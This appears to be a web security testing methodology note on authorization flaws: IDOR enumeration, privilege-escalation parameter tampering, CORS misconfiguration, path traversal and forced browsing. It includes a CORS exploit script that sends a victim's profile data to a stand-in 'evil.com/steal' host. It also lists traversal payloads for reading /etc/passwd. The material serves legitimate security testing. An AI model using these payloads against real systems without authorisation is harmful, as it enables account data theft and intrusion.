---
title: "Phase 5 - Authorization & Access Control Testing"
tags:
  - methodology
  - authorization
  - idor
  - privilege-escalation
  - cors
phase: 5
created: 2026-05-27
status: active
---

# Phase 5 - Authorization & Access Control Testing

## Purpose

Authentication proves who you are. Authorization controls what you can do. Authorization flaws - especially IDOR and privilege escalation - are among the most common and impactful bugs in modern web applications.

> **ZSeano's principle:** If they aren't checking that I own the ID I'm querying, what else have they forgotten to do permission checks on? IDORs are fun to find because sometimes you discover the entire web app is broken.


## 5.1 IDOR (Insecure Direct Object Reference)

IDOR occurs when an application uses user-controlled input to access objects without verifying the user has permission.

### Integer-Based IDOR

```bash
# Basic IDOR test
GET /api/user/1        → your account
GET /api/user/2        → someone else's account?

GET /api/orders/1001   → your order
GET /api/orders/1002   → someone else's order?

# Use Burp Intruder to enumerate
# Set position: /api/user/§1§
# Payload: numbers 1-1000
# Look for: different response sizes, 200 vs 403
```

### GUID/UUID-Based IDOR

GUIDs look unguessable but may be leaked elsewhere:

```bash
# Search for GUID leakage:
# - Public profile pages (view source)
# - API responses that include other users' IDs
# - Google-indexed pages with GUIDs in URLs
# - JavaScript files referencing GUIDs

# Even if you see a GUID, try replacing it with an integer
GET /api/appointments/2b7498e3-9634-4667-b9ce-a8e81428641e
→ try:
GET /api/appointments/1
```

### IDOR via Parameter Injection

```bash
# JSON POST body - inject an ID parameter
POST /api/profile/update
{"username": "newname"}
→ try:
{"username": "newname", "id": 2}
{"username": "newname", "user_id": 2}
{"username": "newname", "userId": 2}

# PUT requests are especially prone to this
PUT /api/profile
{"name": "test", "id": 1337}
```

### IDOR Checklist

```
[ ] Test all endpoints that return user-specific data
[ ] Test all endpoints that modify user-specific data
[ ] Try integer IDs, GUIDs, and hashes
[ ] Try injecting ID parameters into JSON bodies
[ ] Test GET → POST method switching (different code paths)
[ ] Test with two separate accounts (Account A reads Account B's data)
[ ] Check mobile app API endpoints separately
[ ] Look for ID leakage in responses, source code, and indexed pages
[ ] Test: can a free user access paid features by changing an ID?
[ ] Test: can a guest perform moderator/admin actions?
```

> **ZSeano's tip:** I also try simply injecting ID parameters. Anytime you see JSON POST data, try injecting a new parameter name. When the JSON is parsed server-side you literally have no idea how it may handle it, so why not try?


## 5.2 Horizontal vs Vertical Privilege Escalation

**Horizontal:** Access another user's data at the same privilege level (IDOR)
**Vertical:** Access functionality reserved for a higher privilege level

### Vertical Privilege Escalation

```bash
# Access admin endpoints as a regular user
GET /admin/users
GET /admin/dashboard
POST /admin/delete-user

# Modify role/privilege parameters
POST /api/profile/update
{"role": "admin"}
{"isAdmin": true}
{"permissions": ["admin", "superuser"]}

# Burp Match & Replace - flip feature flags
# Settings → Match and Replace → Add rule:
# Match: "isAdmin":false
# Replace: "isAdmin":true
```

### Testing with Multiple Accounts

The most reliable way to test authorization:

```
1. Create Account A (attacker) and Account B (victim)
2. With Account B, create a resource (post, order, document)
3. Note the resource ID
4. Switch to Account A
5. Try to read, modify, or delete Account B's resource
6. If successful → IDOR/authorization flaw
```

**Autorize (Burp extension) automates this:**

```
1. Configure Autorize with Account B's session cookie
2. Browse the app as Account A
3. Autorize replays every request with Account B's cookie
4. Flags requests where the response is the same (unauthorized access)
```


## 5.3 CORS Misconfiguration

CORS misconfigurations allow malicious websites to read responses from the target.

```bash
# Test by adding Origin header to requests
curl -H "Origin: https://evil.com" https://api.target.com/user/profile -v
# Look for: Access-Control-Allow-Origin: https://evil.com
# And: Access-Control-Allow-Credentials: true

# Common bypass attempts:
Origin: https://evil.com                    # Basic test
Origin: https://target.com.evil.com        # Suffix match bypass
Origin: https://eviltarget.com             # Prefix match bypass
Origin: null                               # Null origin (sandboxed iframes)
Origin: https://notreallytarget.com        # Substring match
```

**CORS exploitation PoC:**

```html
<script>
  fetch("https://api.target.com/user/profile", {
    credentials: "include",
  })
    .then((r) => r.text())
    .then((data) => {
      fetch("https://evil.com/steal?data=" + btoa(data));
    });
</script>
```

**CORS checklist:**

```
[ ] Does the API reflect arbitrary Origin values?
[ ] Is Access-Control-Allow-Credentials: true set?
[ ] Is the null origin accepted?
[ ] Does a subdomain wildcard allow attacker-controlled subdomains?
[ ] Are sensitive endpoints (profile, tokens) affected?
```


## 5.4 Path Traversal & Forced Browsing

```bash
# Path traversal
GET /download?file=report.pdf
→ try:
GET /download?file=../../../etc/passwd
GET /download?file=....//....//....//etc/passwd
GET /download?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd
GET /download?file=..%252f..%252fetc%252fpasswd

# Forced browsing - access pages without going through normal flow
# Example: skip payment step
GET /checkout/step1 → /checkout/step2 → /checkout/step3
→ try accessing /checkout/step3 directly without completing step1/step2
```


## 5.5 Authorization Testing Checklist

- [ ] Tested IDOR on all user-specific endpoints (read and write)
- [ ] Tested with two separate accounts
- [ ] Tested GUID-based IDs (tried integer replacement)
- [ ] Tested JSON parameter injection for ID fields
- [ ] Tested vertical privilege escalation (user → admin)
- [ ] Tested role/permission parameter manipulation
- [ ] Tested CORS misconfiguration on API endpoints
- [ ] Tested path traversal on file download/include endpoints
- [ ] Tested forced browsing (skipping steps in multi-step flows)
- [ ] Used Autorize extension for automated coverage


## Decision Points

| Finding                      | Next Action                                              |
| ---------------------------- | -------------------------------------------------------- |
| IDOR on read endpoint        | Test same pattern on write/delete endpoints              |
| CORS with credentials        | Build PoC to exfiltrate sensitive data                   |
| Vertical escalation possible | Test all admin functionality                             |
| Path traversal found         | Try to read sensitive files (keys, configs, /etc/passwd) |
| Role parameter accepted      | Test all privilege levels                                |

→ Proceed to **[Phase 6 - Input Validation & Injection Testing](./06-injection.md)**
